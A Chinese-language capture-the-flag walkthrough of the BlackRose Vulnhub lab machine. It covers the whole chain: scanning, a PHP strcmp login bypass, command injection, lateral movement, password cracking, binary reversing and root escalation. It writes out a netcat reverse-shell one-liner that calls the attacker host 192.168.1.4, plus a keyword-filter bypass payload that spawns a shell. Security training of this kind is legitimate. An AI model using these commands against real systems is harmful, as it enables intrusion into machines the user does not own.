## 靶机描述

_这是一台标榜难度为中级的靶机，虽然只有中级，但是在实际操作过程中，有些环节的实践难度不亚于高级的靶机。作者说 easy or hard 完全取决于我们的 level。_

![des](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201160635588.png)


## 信息收集

1. 端口扫描

目标开放了 22，80，3306 端口。

```
# Nmap 7.99 scan initiated Sat Nov 28 14:42:29 2026 as: /usr/lib/nmap/nmap --min-rate 10000 -p- -oA nmapscan/TCPS 192.168.1.29
Nmap scan report for 192.168.1.29
Host is up (0.00051s latency).
Not shown: 65532 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
3306/tcp open  mysql
MAC Address: 00:0C:29:62:25:DA (VMware)

# Nmap done at Sat Nov 28 14:42:31 2026 -- 1 IP address (1 host up) scanned in 1.75 seconds
```

2. 详细信息扫描

```
# Nmap 7.99 scan initiated Sat Nov 28 14:43:04 2026 as: /usr/lib/nmap/nmap -sT -sC -sV -O -p22,80,3306 -oA nmapscan/details 192.168.1.29
Nmap scan report for 192.168.1.29
Host is up (0.00048s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 d1:9b:10:88:15:e9:7a:c4:1a:29:07:3c:21:87:c4:ac (RSA)
|   256 e3:50:0b:c9:e8:f1:68:7f:e7:cf:ec:de:7b:b9:20:a1 (ECDSA)
|_  256 55:0e:96:22:cc:50:20:d9:dd:c2:ff:5b:25:d0:d7:2b (ED25519)
80/tcp   open  http    Apache httpd 2.4.29 ((Ubuntu))
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
| http-title: BlackRose
|_Requested resource was login.php
|_http-server-header: Apache/2.4.29 (Ubuntu)
3306/tcp open  mysql   MySQL (unauthorized)
MAC Address: 00:0C:29:62:25:DA (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.2 - 4.14
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Sat Nov 28 14:43:13 2026 -- 1 IP address (1 host up) scanned in 8.60 seconds
```


3. 漏洞脚本扫描

```
# Nmap 7.99 scan initiated Sat Nov 28 14:54:10 2026 as: /usr/lib/nmap/nmap --script=vuln -p22,80,3306 -oA nmapscan/vulns 192.168.1.29
Nmap scan report for 192.168.1.29
Host is up (0.00059s latency).

PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|       httponly flag not set
|   /login.php: 
|     PHPSESSID: 
|_      httponly flag not set
| http-enum: 
|_  /login.php: Possible admin folder
|_http-dombased-xss: Couldn't find any DOM based XSS.
|_http-csrf: Couldn't find any CSRF vulnerabilities.
|_http-sql-injection: ERROR: Script execution failed (use -d to debug)
3306/tcp open  mysql
MAC Address: 00:0C:29:62:25:DA (VMware)

# Nmap done at Sat Nov 28 14:54:42 2026 -- 1 IP address (1 host up) scanned in 31.40 seconds
```

详细信息扫描和漏洞脚本扫描没有给我们太多的信息。


## WEB 渗透

### 前端登录界面绕过

我们访问 80 端口，展现给我们的是一个登录界面。没有其他有关于 CMS 的信息。也没有发现任何弱口令的漏洞。我们尝试注册一个用户 retro:000000 进入后台。

![p1](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201162156514.png)

![p2](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201162503096.png)

后台中有一个 command 参数，我们非常感兴趣。因为很有可能这里存在命令注入的漏洞。但是我们的用户当前不是 admin 。没有资格测试这个参数。

这个网站是有 php 开发的。前端的登陆界面使用了 strcmp 这个函数。这是存在缺陷的，可以让我们输入任意密码登录 admin 的账号。_(这个是后期白盒测试获得的源码，前期信息收集根本发现不了源码。)_

![strcmp](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201163928050.png)

我们使用 Burp suite 这个软件。我们将 password 参数名改成 password[] 这个名称。这样无论输入什么密码，我们都能够通过 strcmp 的检验，进入后台。

![p3](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201163626113.png)

![p4](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201163644786.png)


### RCE 获得立足点

进入后台后，我们发现了一串字符 Signature 的hash 值。我们猜测这可能是 admin 的登录凭据。我们使用 john 破解这串字符串。

```txt
$2y$10$6VJPFCWDVzHO0aGZoAIdZOGbdQ28AUhRvpya5sNcDmplkjws2JKCK
```

![p5](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201164454972.png)

OK！密码是 whoami。但是使用 whoami 无法登录后台。而且，我们已经是 admin 的身份了，这个操作有些多余。经过几番尝试，我们得出结论，这里的 Signature 参数值的明文必须和 Command 的内容一致，这样命令才能够成功的执行。

![p6](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201172323015.png)

通过查询 ai 的方式，我们知道了 whoami 是通过 bcrypto 这个方式加密的。在 kali 上 htpasswd
 工具能够对任意字符进行 bcrypto 加密。

使用下方的命令，我们获得立足点。

```
htpasswd -bnBC 10 "" "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.1.4 5566 >/tmp/f" | tr -d ':\n'
```

![p7](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201172443153.png)

![p8](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201172626508.png)

### 获得 delx 用户的 ssh 凭据

我们当前用户是 www-data。通过权限便利，我们发现可以凭借 delx 的身份执行 /bin/ld.so 这个文件。通过使用 gtfobins 这个网站，我们发现了可以利用这个文件起一个 delx 用户的会话。

![p9](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201173125679.png)

![p10](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201172943341.png)

delx 的家目录下，我们找到了 delx 的私钥。当前会话的交互性非常差，我们想通过 ssh 获得一个交互性好的 shell。

![p](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201172819493.png)

![p11](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201173344661.png)

在登录的过程中，我们发现 id_rsa 找我们要 passphrase。但是我们并不知道这个值。只能够通过 john 工具搭配 rockyou 字典暴力破解这个 passphrase。

![p12](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201173537501.png)

![p13](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201173608013.png)

最终，我们获得了 delx 用户的 ssh 立足点。


## 权限提升

接下来我们的目标是获取靶机的 root 权限。

### 内核提权 pwnkit

首先，我想到了使用内核提权的方式。虽然我们很轻易的获得了 root 的权限，但是这个操作，对靶机造成了不可逆的影响。在这台靶机中，内核提权不是作者的预期解。

![p14](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201174012536.png)

![p15](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201174038911.png)

![p16](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201174244778.png)

### showPassword 文件逆向分析

这是参靠 hacking article  文章的解法。

我们在获得立足点后，常用的提权方式是，查找当前用户可以操作的带有 suid 权限的文件。或者是查找一个可写的文件。我们还要考虑当前用户的所属文件。因为在 CTF 风格的靶机中，常常会考察用户是否能够简易的逆向一个文件。从而获得关键信息。

```
find / -user delx -type f 2>/dev/null
```

我们通过这条命令，成功找到了一个 showPassword 的文件。

![p17](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201174917995.png)

```
scp -i id_rsa delx@192.168.1.29:/usr/bin/blackrose .
```

将这个文件通过 scp 命令复制到本地。先对这个文件进行简易的静态分析。我们发现了一串我们很感兴趣的字符串。很可能是密码。为了了解这个程序的运行逻辑，我们使用 ghidra 工具静态分析这个文件。

![p18](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201175005341.png)

ghidra 的反汇编C语言告诉我们该程序会先检测我们的输入长度，通过将我们的输入和 “gqSFGqAJ” 比较，返回不同的字符串。很明显这里的 “gqSFGqAJ” 是关键信息。

![p19](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201175351536.png)

![p20](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201175425265.png)


### aes 解密 rot47 解混淆获得 yourname 凭据

我们在线网站解密这串密文。

![p21](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201181522504.png)

```
RkZiPVkvxykJVOmxBmitBPeJXqFuxM
```

那么解密后的这串字符是啥呢？在前边登录界面有一个 background-image.jpg 的文件。也就是这张图片。

![p22](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201181740313.jpg)

我们通过使用 steghide 工具，发现这张图片藏有关键信息。

![p23](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201181911381.png)

![p24](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201181945714.png)

而这串字符又是通过 rot47 混淆的。通过解混淆后，我们获得 yourname 的凭据。

![p25](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201182442184.png)

```
s)M8Z=7|8/&YY-zK5L$.w3Su'Q@nGR
DX|g+lfMg^U**\Kzd{S]Hb$FV"o?v#
```

![p26](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201182508325.png)

### bypass waf 获得 root 会话

获得 yourname 立足点后，sudo -l 命令告诉我们，可以使用 root 身份执行这个 blackrose 的文件。但是通过输入测试来看 blackrose 文件读取不了属主为 root 的文件。

![p27](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201182557795.png)

我们先获取我们的第一个 flag。

![p28](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201182835565.png)

![write](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201185305896.png)

既然存在文件读取漏洞，那么我们就使用自己编写的利用脚本提权。在测试过程中，发现这个 blackrose 文件存在过滤，它会过滤 system，bash 这样的关键词。因此我们的构造如下。

![p29](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201182949630.png)

```
<?php
(sy(st)em)('/bin/sh');
?>
```

![p30](../vulnhubScreenShot/Vulnhub%20BlackRose%20靶机渗透实战/IMG-20261201183220453.png)

最终我们获得 root 权限，查看 flag ，完结撒花！！

## 总结

这是一台偏 hard 的靶机。通过前期的端口扫描，我们把 80 端口作为优先突破口。结果是整个靶场最不容易让人想到的部分。这是个个人开发的 WEB 网站，登录用户的校验采用了 strcmp 这个函数。而这个函数很容易通过数组绕过。进入后台后，我们发现了 command 存在 RCE 的漏洞。通过使用 htpasswd 工具构造 Signature 值，我们成功获得初始立足点。在初始立足点处，我们发现 当前用户可以使用 delx 身份执行 /bin/ld.so 文件。这对我们来说是个很好的尝试点。通过这条命令，我们可以一个 delx 的 shell 会话。随后，我们发现了 delx 的密钥。登录 delx 的 ssh 用户。
在获得 root 权限过程中，通过 find 命令找到了作者埋下了关键文件。通过逆向工程，我们获得了 aes 解密的密码。在静态分析中，我们获得了 aes 密文。解密后，我们获得了隐写图片的 pass。通过 steghide 工具的使用，我们获得了经过 rot 47 混淆的 yourname 密码。成功获得了 yourname 立足点，通过对blackrose 的理解，我们劫持文件，获得 root 权限。